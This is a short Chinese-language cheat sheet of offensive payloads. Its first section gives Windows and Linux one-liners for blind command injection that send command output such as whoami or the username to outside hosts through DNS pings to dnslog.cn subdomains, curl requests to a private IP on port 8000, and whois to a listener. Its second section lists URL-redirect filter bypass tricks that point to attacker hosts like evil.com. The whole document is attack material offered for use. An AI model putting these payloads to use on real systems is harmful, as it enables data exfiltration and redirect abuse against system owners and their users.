---
created: 2026-03-26T00:05
updated: 2026-12-05T23:26
---
# 反弹SHELL无回显

## DNS外带

Windows

```cmd
for /F "delims=\" %i in ('whoami') do ping %i.xxx.dnslog.cn
```

```cmd
for /F “delims=\" %i in (‘whoami’) do curl http://192.168.43.190:8000/%i
```

```cmd
ping %USERNAME%.xxx.dnslog.cn
```

Linux

```bash
ping whoami.foxd5a.dnslog.cn
```

```bash
ping $(whoami).dyy8n3.dnslog.cn
```

```bash
curl http://192.168.43.190:8000/`whoami`
```

```bash
whois -h 192.168.233.128 -p 8888 whoami
```

# url跳转限制
利用问号
```
https://www.baidu.com?www.xxx.me
```
利用@
```
https://www.baidu.com@www.xxx.me
```
利用反斜杠
```
https://www.landgrey.me/redirect.php?url=http://www.evil.com/www.landgrey.me
```
利用#
```
https://www.baidu.com#www.xxx.me
```
利用子域名
```
https://www.baidu.com.xxx.me
```
利用畸形url
```
https://landgrey.me/redirect.php?url=http://www.evil.com\.landgrey.me
```
利用跳转IP
```
https://www.ipaddressguide.com/ip修改ip
```
利用xip.io绕过
```
https://www.qq.com.127.0.0.1.xip.io/
```